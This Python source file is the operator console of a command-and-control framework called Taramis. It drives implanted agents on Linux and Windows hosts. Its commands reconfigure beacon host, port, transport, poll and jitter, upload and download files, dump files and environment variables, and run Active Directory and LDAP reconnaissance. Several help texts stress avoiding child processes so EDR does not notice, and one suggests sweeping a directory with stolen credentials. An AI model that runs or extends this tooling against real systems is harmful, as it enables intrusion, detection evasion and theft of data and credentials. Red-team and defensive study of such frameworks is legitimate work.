"""The Taramis operator console (cmd.Cmd).

One instance per console: the local interactive loop, or one per
control-socket connection (headless mode). Shares ServerState with the
rest of the server.
"""

from __future__ import annotations

import cmd
import queue
import shlex
import time
import threading
from difflib import get_close_matches
from pathlib import Path
from typing import List, Optional

try:
    import readline  # line editing + history for the console
except ImportError:  # pragma: no cover - Windows without readline builds
    readline = None  # type: ignore

from taramis_core import REPO_ROOT, ServerState, Agent
from taramis_core import (C, _compile_tlg_to_bc, _compile_template,
                          _complete_module, _complete_path, _resolve_module,
                          _THREAD_OUT)
from taramis_commands import OperatorCommandsMixin

class TaramisCLI(OperatorCommandsMixin, cmd.Cmd):
    """The operator console.

    Conveniences:
    - readline line editing + persistent history (~/.taramis_history)
    - bare module names resolve against wrappers/ (runbc sysinfo)
    - `last` re-runs the previous dispatching command (empty line is a no-op)
    - unknown commands get a "did you mean" hint
    """

    intro = ("Taramis operator console - type 'help' (or '?') for commands;\n"
             "TAB completes, history persists, 'last' re-runs the last command.")

    HISTORY_FILE = Path.home() / ".taramis_history"
    # Commands that never count as "last dispatch" nor repeat on empty line.
    # Pure navigation/status commands never become the "last" dispatch.
    _NAV = {"exit", "quit", "eof", "last", "use", "back", "agents", "jobs",
            "fg", "?", "help", ""}

    def __init__(self, st: ServerState, interactive: bool = True,
                 writer: Optional["_ConnWriter"] = None):
        super().__init__()
        self.st = st
        self.interactive = interactive
        # Output routing for remote (control-socket) consoles:
        # when set, _THREAD_OUT installs this writer for our tail thread so
        # streamed agent output goes to the right client connection.
        self._writer = writer
        self.cur_agent: Optional[int] = None
        self._last_cmd: Optional[str] = None
        self._tail_stop = threading.Event()
        self._tail_thread = threading.Thread(target=self._tail_loop, daemon=True)
        self._tail_thread.start()
        if self.interactive:
            self._load_history()

    def _stop_tail(self) -> None:
        self._tail_stop.set()
        if self._tail_thread.is_alive() and self._tail_thread is not threading.current_thread():
            self._tail_thread.join(timeout=1.0)

    # ---- terminal / readline plumbing --------------------------------

    def _load_history(self) -> None:
        if readline is None:
            return
        try:
            readline.read_history_file(str(self.HISTORY_FILE))
        except OSError:
            pass

    def _save_history(self) -> None:
        if readline is None or not self.interactive:
            return
        try:
            readline.set_history_length(1000)
            readline.write_history_file(str(self.HISTORY_FILE))
        except OSError:
            pass

    @property
    def prompt(self) -> str:
        if self.cur_agent is None:
            return f"{C.CYAN}taramis{C.RESET}> "
        a = self.st.get(self.cur_agent)
        plat = a.platform if a else "?"
        return (f"{C.CYAN}taramis{C.RESET}"
                f"({C.GREEN}{self.cur_agent}·{plat}{C.RESET})> ")

    def precmd(self, line: str) -> str:
        cmdname = line.strip().split()[0].lower() if line.strip() else ""
        if cmdname not in self._NAV:
            self._last_cmd = line.strip()
        return line

    def emptyline(self) -> bool:
        """An empty line does nothing (`last` re-runs the previous command)."""
        return False

    def default(self, line: str) -> None:
        first = line.strip().split()[0] if line.strip() else ""
        candidates = [n[3:] for n in dir(self) if n.startswith("do_")]
        hits = get_close_matches(first, candidates, n=2, cutoff=0.6)
        hint = f" (did you mean: {' / '.join(hits)}?)" if hits else ""
        print(f"{C.RED}unknown command: {first}{C.RESET}{hint}")
        print("type 'help' or '?' for the command list")

    def _tail_loop(self) -> None:
        # Prints agent outputs opportunistically without blocking the CLI.
        if self._writer is not None:
            _THREAD_OUT.install(self._writer)
        while not self._tail_stop.is_set():
            time.sleep(0.05)
            a = self.st.get(self.cur_agent) if self.cur_agent else None
            if not a:
                continue
            try:
                msg = a.out_q.get_nowait()
            except queue.Empty:
                continue
            print(msg, end="")

    # ---- top-level navigation -----------------------------------------

    def _agents_table(self) -> None:
        agents = self.st.list_agents()
        if not agents:
            print(f"{C.DIM}(no agents connected){C.RESET}")
            return
        for a in agents:
            mark = f"{C.GREEN}*{C.RESET}" if a.aid == self.cur_agent else " "
            extra = ""
            if a.transport in ("http", "https"):
                idle = time.monotonic() - a.last_seen if a.last_seen else -1
                idle_s = f"{idle:.0f}s" if idle >= 0 else "-"
                extra = f"  transport={a.transport} (seen {idle_s} ago)"
            elif a.transport == "link":
                parent = self.st.get(a.link_parent) if a.link_parent else None
                via = parent.aid if parent else "?"
                extra = f"  transport=link (via relay {via})"
            elif a.dead_tcp:
                extra = f"  {C.DIM}transport=tcp (closed, may reattach){C.RESET}"
            print(f"{mark} {C.BOLD}{a.aid}{C.RESET}  {a.addr[0]}:{a.addr[1]}"
                  f"  platform={a.platform}{extra}  jobs={len(a.jobs)}")

    def do_agents(self, arg: str) -> None:
        """agents

List connected agents (the current session is marked with *)."""
        self._agents_table()

    def do_use(self, arg: str) -> None:
        """use [agent_id]

Enter an agent session. Without an id, selects the first connected agent."""
        arg = arg.strip()
        if not arg:
            agents = self.st.list_agents()
            if not agents:
                print("no agent connected yet")
                return
            aid = agents[0].aid
        else:
            try:
                aid = int(arg)
            except ValueError:
                print("usage: use [agent_id]")
                return
        if not self.st.get(aid):
            print("unknown agent; run 'agents' to list ids")
            return
        self.cur_agent = aid

    def do_back(self, arg: str) -> None:
        """back

Leave current agent session."""
        self.cur_agent = None

    def do_exit(self, arg: str) -> bool:
        """exit

Quit the server CLI."""
        self._save_history()
        return True

    do_quit = do_exit

    def do_EOF(self, arg: str) -> bool:
        """EOF (Ctrl-D)

Exit the CLI cleanly instead of looping on end of input."""
        print()
        return self.do_exit(arg)

    def complete_use(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        ids = [str(a.aid) for a in self.st.list_agents()]
        return [i for i in ids if i.startswith(text)]

    # ---- agent session helpers -----------------------------------------

    def _require_agent(self) -> Optional[Agent]:
        if self.cur_agent is None:
            print("not in an agent session; use: use <id>  (or 'use' alone)")
            return None
        a = self.st.get(self.cur_agent)
        if not a:
            print("agent disconnected")
            self.cur_agent = None
            return None
        return a

    def _run_and_wait(self, a: Agent, bc: bytes, desc: str, timeout_s: float = 60.0) -> int:
        jid = a.enqueue_bc(bc, desc)
        print(f"queued job [{jid}]")
        t0 = time.time()
        while True:
            if a.is_done(jid):
                return jid
            if time.time() - t0 > timeout_s:
                print("(timeout waiting for job)")
                return jid
            time.sleep(0.05)

    # ---- jobs -----------------------------------------------------------

    def do_jobs(self, arg: str) -> None:
        """jobs

List jobs for the current agent."""
        a = self._require_agent()
        if not a:
            return
        with a.lock:
            if not a.jobs:
                print("(no jobs)")
                return
            for j in a.jobs:
                color = {"done": C.GREEN, "running": C.YELLOW}.get(j.state, C.DIM)
                print(f"[{j.jid}] {color}{j.state:7s}{C.RESET}  {j.desc}")

    def do_fg(self, arg: str) -> None:
        """fg <job_id>

Stream agent output until the specified job is done."""
        a = self._require_agent()
        if not a:
            return
        try:
            jid = int(arg.strip())
        except ValueError:
            print("usage: fg <job_id>")
            return
        t0 = time.time()
        while True:
            try:
                msg = a.out_q.get(timeout=0.1)
                print(msg, end="")
            except queue.Empty:
                pass
            if a.is_done(jid):
                took = time.time() - t0
                print(f"{C.DIM}[job {jid} done in {took:.1f}s]{C.RESET}")
                return
            cur = self.st.get(a.aid)
            if cur is None or (cur.dead_tcp and cur.transport == "tcp"):
                # agent dropped mid-follow: stop instead of hanging forever
                # (the session is kept: an agent that just switched transport
                # reattaches with its beacon id and can be followed again)
                print(f"{C.RED}[agent disconnected while following job {jid}]{C.RESET}")
                return
            if time.time() - t0 > 120.0:
                print(f"{C.RED}[job {jid} still running after 120s; giving up on fg]"
                      f"{C.RESET} (keep polling with: fg {jid})")
                return

    # ---- bytecode execution ----------------------------------------------

    def _send_module(self, foreground: bool, arg: str) -> None:
        a = self._require_agent()
        if not a:
            return
        parts = shlex.split(arg)
        if not parts:
            print("usage: runbc <module> [args...]")
            print("  <module> is a .bc/.tlg file or a wrappers/ name")
            return
        name = parts[0]
        argv = parts[1:]
        resolved = _resolve_module(name)
        if resolved is None:
            print(f"{C.RED}module not found: {name}{C.RESET}")
            wrappers = sorted(p.stem for p in (REPO_ROOT / "wrappers").glob("*.bc"))
            if wrappers:
                print(f"{C.DIM}available wrappers: {' '.join(wrappers)}{C.RESET}")
            return
        path = resolved
        try:
            if path.suffix.lower() in (".tlg", ".mbc1"):  # .mbc1 = legacy alias
                blob = _compile_tlg_to_bc(path)
            else:
                blob = path.read_bytes()
        except Exception as e:
            print(f"{C.RED}{e}{C.RESET}")
            return
        desc = f"{name} {' '.join(argv)}".strip()
        jid = a.enqueue_bc(blob, desc, args=argv)
        if foreground:
            print(f"{C.DIM}[-> agent] job [{jid}] {desc}{C.RESET}")
            self.do_fg(str(jid))
        else:
            print(f"[queued] job [{jid}] {desc} (follow with: fg {jid})")

    def do_runbc(self, arg: str) -> None:
        """runbc <module> [args...]

Send a bytecode module to the agent and follow its output.
<module> is a .bc/.tlg file path or a bare wrappers/ name
(e.g. 'runbc sysinfo' or 'runbc fs_list /etc')."""
        self._send_module(foreground=True, arg=arg)

    def do_bgbc(self, arg: str) -> None:
        """bgbc <module> [args...]

Same as runbc, but queues the job in the background (fg <id> to follow)."""
        self._send_module(foreground=False, arg=arg)

    def do_sleep(self, arg: str) -> None:
        """sleep <seconds>

Pause for <seconds> (useful in -c scripted sessions)."""
        try:
            dur = float(arg.strip())
        except ValueError:
            dur = 1.0
        time.sleep(max(0.0, min(60.0, dur)))

    def do_last(self, arg: str) -> None:
        """last

Re-run the previous dispatching command (runbc, builtins, ...) verbatim."""
        if not self._last_cmd:
            print("nothing to re-run yet")
            return
        print(f"{C.DIM}[re-run] {self._last_cmd}{C.RESET}")
        self.onecmd(self._last_cmd)

    def complete_runbc(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        return _complete_module(text)

    complete_bgbc = complete_runbc

    # ---- builtins (compiled templates) -------------------------------------

    def _tpl(self, a: Agent, name: str) -> Path:
        plat = a.platform if a.platform in ("linux", "windows") else "linux"
        return REPO_ROOT / "agents" / "builtins" / plat / f"{name}.tlg"

    def do_pwd(self, arg: str) -> None:
        """pwd

Print current working directory (agent-side)."""
        a = self._require_agent()
        if not a:
            return
        bc = _compile_template(self._tpl(a, "pwd"))
        jid = a.enqueue_bc(bc, "pwd")
        print(f"{C.DIM}[job {jid}] pwd{C.RESET}")
        self.do_fg(str(jid))

    def do_c2(self, arg: str) -> None:
        """c2 [show|set host <h>|set port <p>|set transport <tcp|http> [port]|set poll <ms>|set jitter <ms>]

Show or reconfigure the agent's live C2 profile (config store category
"C2"). Changes apply on the next poll/beacon cycle; changing the transport,
host or port causes an immediate reconnect/beacon to the new endpoint.

- `c2` or `c2 show`            print the live profile (agent-side)
- `c2 set host 10.0.0.5`       point the agent at another C2 host
- `c2 set port 9090`           ... another port
- `c2 set transport http 9080` switch to HTTP beacons (optionally port too)
- `c2 set transport tcp`       back to the persistent TCP protocol
- `c2 set poll 1000`           base beacon interval, ms
- `c2 set jitter 250` (or `c2 jitter 250`) random extra delay, ms"""
        a = self._require_agent()
        if not a:
            return
        parts = shlex.split(arg)
        cmd = parts[0] if parts else "show"

        if cmd == "show":
            bc = _compile_template(self._tpl(a, "c2get"))
            jid = a.enqueue_bc(bc, "c2 show")
            print(f"{C.DIM}[job {jid}] c2 show{C.RESET}")
            self.do_fg(str(jid))
            return

        if cmd == "jitter":
            parts = ["set", "jitter"] + parts[1:]
            cmd = "set"

        if cmd != "set" or len(parts) < 3:
            print("usage: c2 [show]")
            print("       c2 set host <host>")
            print("       c2 set port <port>")
            print("       c2 set transport <tcp|http> [port]")
            print("       c2 set poll <ms>")
            print("       c2 set jitter <ms>")
            return
        if parts[1] not in ("host", "port", "transport", "poll", "jitter"):
            print(f"{C.RED}unknown key: {parts[1]}{C.RESET} "
                  f"(host|port|transport|poll|jitter)")
            return

        if parts[1] == "transport":
            mode = parts[2].lower()
            if mode not in ("tcp", "http", "https"):
                print(f"{C.RED}transport must be tcp, http or https{C.RESET}")
                return
            if len(parts) >= 4 and parts[3].isdigit():
                # New endpoint + transport switched atomically in ONE job:
                # two separate jobs would leave the agent speaking TCP to
                # the HTTP listener (or the reverse) between the two
                # updates, and it would hang on that connection.
                self._send_module(True, f"c2set BOTH {parts[3]} {mode}")
            else:
                print(f"{C.RED}switching transport needs the new beacon port{C.RESET}")
                print("       e.g. c2 set transport http 9080")
                print("       (the TCP console port and the HTTP beacon port differ,)")
                print("        so the agent must switch endpoint and transport at once)")
            return

        key = {"host": "HOST", "port": "PORT", "poll": "POLL",
               "jitter": "JITR"}[parts[1]]
        if key in ("POLL", "JITR") and not parts[2].isdigit():
            print(f"{C.RED}{parts[1]} expects a number of milliseconds{C.RESET}")
            return
        self._send_module(True, f"c2set {key} {parts[2]}")

    # ---- convenience builtins backed by wrappers/ -------------------------

    def _shortcut(self, modname: str, extra_args: str = "") -> None:
        """Run wrappers/<modname> foreground as if it were a console builtin."""
        arg = modname + (" " + extra_args if extra_args else "")
        arg = arg.strip()
        self._send_module(True, arg)

    def do_ps(self, arg: str) -> None:
        """ps [aux|ef|...]

List running processes (wrappers/ps, forwarded arguments go to `ps`)."""
        self._shortcut("ps", arg)

    def do_whoami(self, arg: str) -> None:
        """whoami

Print the current user (wrappers/whoami)."""
        self._shortcut("whoami")

    def do_env(self, arg: str) -> None:
        """env

Dump the agent's environment variables (wrappers/env)."""
        self._shortcut("env")

    def do_hostname(self, arg: str) -> None:
        """hostname

Print the machine name (wrappers/hostname)."""
        self._shortcut("hostname")

    # ---- file / introspection builtins (templates in agents/builtins/) ---

    def do_cat(self, arg: str) -> None:
        """cat <remote_path>

Print a whole file from the agent (full dump, no size cap)."""
        a = self._require_agent()
        if not a:
            return
        path = arg.strip().strip('"')
        if not path:
            print("usage: cat <remote_path>")
            return
        bc = _compile_template(self._tpl(a, "cat"), __PATH__=path)
        jid = a.enqueue_bc(bc, f"cat {path}")
        print(f"{C.DIM}[job {jid}] cat {path}{C.RESET}")
        self.do_fg(str(jid))

    def do_id(self, arg: str) -> None:
        """id

Print the agent's user identity (uid/gid + names on Linux,
GetUserNameW on Windows) - zero fork."""
        a = self._require_agent()
        if not a:
            return
        bc = _compile_template(self._tpl(a, "id"))
        jid = a.enqueue_bc(bc, "id")
        print(f"{C.DIM}[job {jid}] id{C.RESET}")
        self.do_fg(str(jid))

    def do_uptime(self, arg: str) -> None:
        """uptime

Print uptime and load average (Linux: /proc, Windows: GetTickCount64)."""
        a = self._require_agent()
        if not a:
            return
        bc = _compile_template(self._tpl(a, "uptime"))
        jid = a.enqueue_bc(bc, "uptime")
        print(f"{C.DIM}[job {jid}] uptime{C.RESET}")
        self.do_fg(str(jid))

    def do_netstat(self, arg: str) -> None:
        """netstat

List TCP sockets (listening + connected) with state.
Linux: /proc/net/tcp{,6}, Windows: GetExtendedTcpTable."""
        a = self._require_agent()
        if not a:
            return
        bc = _compile_template(self._tpl(a, "netstat"))
        jid = a.enqueue_bc(bc, "netstat")
        print(f"{C.DIM}[job {jid}] netstat{C.RESET}")
        self.do_fg(str(jid))

    def do_grep(self, arg: str) -> None:
        """grep <pattern> <remote_path>

Print the lines of a remote file matching a POSIX regex. Zero fork
(the agent's RE_MATCH hostcall does the matching)."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        if len(parts) != 2:
            print("usage: grep <pattern> <remote_path>")
            return
        pattern, path = parts
        bc = _compile_template(self._tpl(a, "grep"),
                               __PATTERN__=pattern, __PATH__=path)
        jid = a.enqueue_bc(bc, f"grep {pattern} {path}")
        print(f"{C.DIM}[job {jid}] grep {pattern} {path}{C.RESET}")
        self.do_fg(str(jid))

    # ---- network / directory recon builtins (templates in builtins/) ---

    def complete_dns(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        return [t for t in ("a", "srv") if t.startswith(text)]

    def do_dns(self, arg: str) -> None:
        """dns <name> [a|srv] [server]

Resolve a name from the agent WITHOUT nslookup/dig/getent/Resolve-DnsName:
a raw UDP DNS query (A or SRV) via FFI on the agent's own socket. The
nameserver comes from the OS configuration unless [server] is given.
SRV records are the AD recon primitive (_ldap._tcp.dc._msdcs.<domain>)."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        if not parts:
            print("usage: dns <name> [a|srv] [server]")
            return
        name = parts[0]
        rtype = "a"
        server = ""
        if len(parts) > 1:
            if parts[1] in ("a", "srv"):
                rtype = parts[1]
                if len(parts) > 2:
                    server = parts[2]
            else:
                server = parts[1]
        bc = _compile_template(self._tpl(a, "dns"),
                               __NAME__=name, __TYPE__=rtype, __SERVER__=server)
        label = f"dns {name} {rtype}".strip() + (f" {server}" if server else "")
        jid = a.enqueue_bc(bc, label)
        print(f"{C.DIM}[job {jid}] {label}{C.RESET}")
        self.do_fg(str(jid))

    def complete_ad(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        return [t for t in ("dc", "users", "groups", "localgroups",
                            "shares", "sessions", "user")
                if t.startswith(text)]

    def do_ad(self, arg: str) -> None:
        """ad [dc|users|groups|localgroups|shares|sessions|user] [arg]

Active Directory recon from the agent, WITHOUT net.exe/nltest/wmic/
PowerShell - raw NetApi32 / directory-configuration reads only:
  dc                       locate the domain controller (DsGetDcName)
  users [dc|server]        account names (domain SAM via a DC, else local)
  groups [dc|server]       domain global groups
  localgroups [server]     local groups of the host
  shares [server]          shared resources
  sessions [server]        WHO is connected right now (prime telemetry)
  user <name>              one account's details
On Linux the command reports the host's own domain-join configuration
(kerberos realm, KDCs, sssd domains, samba workgroup) from plain files."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        what = parts[0] if parts else "dc"
        who = parts[1] if len(parts) > 1 else ""
        bc = _compile_template(self._tpl(a, "ad"), __WHAT__=what, __ARG__=who)
        label = f"ad {what}".strip() + (f" {who}" if who else "")
        jid = a.enqueue_bc(bc, label)
        print(f"{C.DIM}[job {jid}] {label}{C.RESET}")
        self.do_fg(str(jid))

    def complete_vm(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        return [t for t in ("stat", "procs", "globals", "mem", "socks",
                            "cfg", "ffi", "hooks", "all") if t.startswith(text)]

    def do_vm(self, arg: str) -> None:
        """vm [stat|procs|globals|mem|socks|cfg|ffi|hooks|all]

Live introspection of the AGENT'S OWN VM (VM_INTROSPECT hostcall, zero
fork): stack/frames depth, loaded procedures, non-nil globals, managed
memory handles, open sockets, the live config store (C2 profile, policy
flags), resolved FFI symbols, and installed FFI dispatch hooks.
Default section: stat.
Debug a beacon that has been running for days straight from the console."""
        a = self._require_agent()
        if not a:
            return
        what = arg.strip() or "stat"
        bc = _compile_template(self._tpl(a, "vm"), __WHAT__=what)
        jid = a.enqueue_bc(bc, f"vm {what}")
        print(f"{C.DIM}[job {jid}] vm {what}{C.RESET}")
        self.do_fg(str(jid))

    def do_ldap(self, arg: str) -> None:
        """ldap <base> [<filter>] [host=<host:port>] [bind=<dn>] [pass=<pw>]

Free LDAP search from the agent WITHOUT ldapsearch/python-ldap: the agent
talks to the directory through raw libldap FFI (zero fork). Anonymous when
no bind credentials are given; host defaults to 127.0.0.1:389. Filters
may contain spaces if quoted:
  ldap dc=corp,dc=purple
  ldap ou=people,dc=corp "(objectClass=inetOrgPerson)" bind=cn=admin,dc=corp,dc=purple pass=secret
Purple use: sweep the directory with sampled/stolen credentials from a
legit user session - no child process for the EDR to watch."""
        a = self._require_agent()
        if not a:
            return
        if a.platform not in ("linux",):
            print("ldap: linux builtin for now (wldap32 twin pending)")
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        base = ""
        filt_tokens: List[str] = []
        host = "127.0.0.1"
        port = "389"
        bind = ""
        pw = ""
        for tok in parts:
            if tok.startswith("host="):
                hv = tok[5:]
                if ":" in hv:
                    host, _, port = hv.rpartition(":")
                else:
                    host = hv
            elif tok.startswith("bind="):
                bind = tok[5:]
            elif tok.startswith("pass="):
                pw = tok[5:]
            elif not base:
                base = tok
            else:
                filt_tokens.append(tok)
        if not base:
            print("usage: ldap <base> [<filter>] [host=<h:port>] [bind=<dn>] [pass=<pw>]")
            return
        bc = _compile_template(self._tpl(a, "ldap"),
                               __HOST__=host, __PORT__=port, __BASE__=base,
                               __FILTER__=" ".join(filt_tokens),
                               __BIND__=bind, __PASS__=pw)
        label = f"ldap {base}" + (f" {' '.join(filt_tokens)}" if filt_tokens else "")
        jid = a.enqueue_bc(bc, label)
        print(f"{C.DIM}[job {jid}] {label}{C.RESET}")
        self.do_fg(str(jid))

    def do_modules(self, arg: str) -> None:
        """modules

List loaded kernel modules (Linux /proc/modules; notice on Windows)."""
        a = self._require_agent()
        if not a:
            return
        bc = _compile_template(self._tpl(a, "modules"))
        jid = a.enqueue_bc(bc, "modules")
        print(f"{C.DIM}[job {jid}] modules{C.RESET}")
        self.do_fg(str(jid))


    def complete_c2(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        opts = ["show", "set"]
        if text:
            return [o for o in opts if o.startswith(text)]
        return opts

    def do_fs(self, arg: str) -> None:
        """fs on [root] | fs off

Enable/disable agent filesystem access at runtime via config.set("POLY", "FS", ...).

Notes:
- This changes the agent VM policy from inside the VM.
- If you pass a root, it also sets FS root jail via "FSRT".
"""
        a = self._require_agent()
        if not a:
            return
        parts = shlex.split(arg)
        if not parts or parts[0] not in ("on", "off"):
            print("usage: fs on [root] | fs off")
            return
        mode = parts[0]
        root = parts[1] if len(parts) > 1 else ""
        name = "fs_on" if mode == "on" else "fs_off"
        bc = _compile_template(self._tpl(a, name), __ROOT__=root)
        jid = a.enqueue_bc(bc, f"fs {mode}")
        print(f"{C.DIM}[job {jid}] fs {mode}{C.RESET}")
        self.do_fg(str(jid))

    def do_cd(self, arg: str) -> None:
        """cd <path>

Change directory on the agent."""
        a = self._require_agent()
        if not a:
            return
        path = arg.strip().strip('"')
        if not path:
            print("usage: cd <path>")
            return
        if path.startswith("'") and path.endswith("'") and len(path) >= 2:
            path = path[1:-1]
        bc = _compile_template(self._tpl(a, "cd"), __PATH__=path)
        jid = a.enqueue_bc(bc, f"cd {path}")
        print(f"{C.DIM}[job {jid}] cd {path}{C.RESET}")
        self.do_fg(str(jid))

    def do_ls(self, arg: str) -> None:
        """ls [path]

List a directory on the agent."""
        a = self._require_agent()
        if not a:
            return
        path = arg.strip().strip('"') or "."
        bc = _compile_template(self._tpl(a, "ls"), __PATH__=path)
        jid = a.enqueue_bc(bc, f"ls {path}")
        print(f"{C.DIM}[job {jid}] ls {path}{C.RESET}")
        self.do_fg(str(jid))

    def do_upload(self, arg: str) -> None:
        """upload <local_path> <remote_path>

Upload a local file to the agent."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        if len(parts) != 2:
            print("usage: upload <local_path> <remote_path>")
            return
        local_p = Path(parts[0]).expanduser()
        remote_p = parts[1]
        if not local_p.exists():
            print("local file not found")
            return
        data = local_p.read_bytes()
        bc = _compile_template(
            self._tpl(a, "upload"),
            __REMOTE__=remote_p,
            __DATA_HEX__=data.hex(),
        )
        jid = a.enqueue_bc(bc, f"upload {local_p} -> {remote_p}")
        print(f"{C.DIM}[job {jid}] upload {local_p.name} ({len(data)} bytes) -> {remote_p}{C.RESET}")
        self.do_fg(str(jid))

    def complete_upload(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        # complete only the first argument (local path)
        parts = line.split()
        if len(parts) <= 2:
            return _complete_path(text)
        return []

    def do_download(self, arg: str) -> None:
        """download <remote_path> <local_path>

Download a remote file from the agent."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        if len(parts) != 2:
            print("usage: download <remote_path> <local_path>")
            return
        remote_p = parts[0]
        local_p = Path(parts[1]).expanduser()

        # clear any stale payloads
        try:
            while True:
                a.bin_q.get_nowait()
        except queue.Empty:
            pass

        bc = _compile_template(self._tpl(a, "download"), __REMOTE__=remote_p)
        jid = a.enqueue_bc(bc, f"download {remote_p} -> {local_p}")
        print(f"{C.DIM}[job {jid}] download {remote_p} -> {local_p}{C.RESET}")

        # wait for DONE + BINHEX
        t0 = time.time()
        payload: Optional[str] = None
        while True:
            if payload is None:
                try:
                    payload = a.bin_q.get(timeout=0.1)
                except queue.Empty:
                    pass
            if a.is_done(jid) and payload is not None:
                break
            if not self.st.get(a.aid):
                print(f"{C.RED}[agent disconnected during download]{C.RESET}")
                self.cur_agent = None
                return
            if time.time() - t0 > 60.0:
                print(f"{C.RED}(timeout waiting for download){C.RESET}")
                return

        try:
            data = bytes.fromhex(payload)
        except ValueError:
            print("(bad BINHEX payload)")
            return
        local_p.parent.mkdir(parents=True, exist_ok=True)
        local_p.write_bytes(data)
        print(f"saved {len(data)} bytes to {local_p}")

    def complete_download(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        # complete only the second argument (local path)
        parts = line.split()
        if len(parts) == 3:
            return _complete_path(text)
        return []
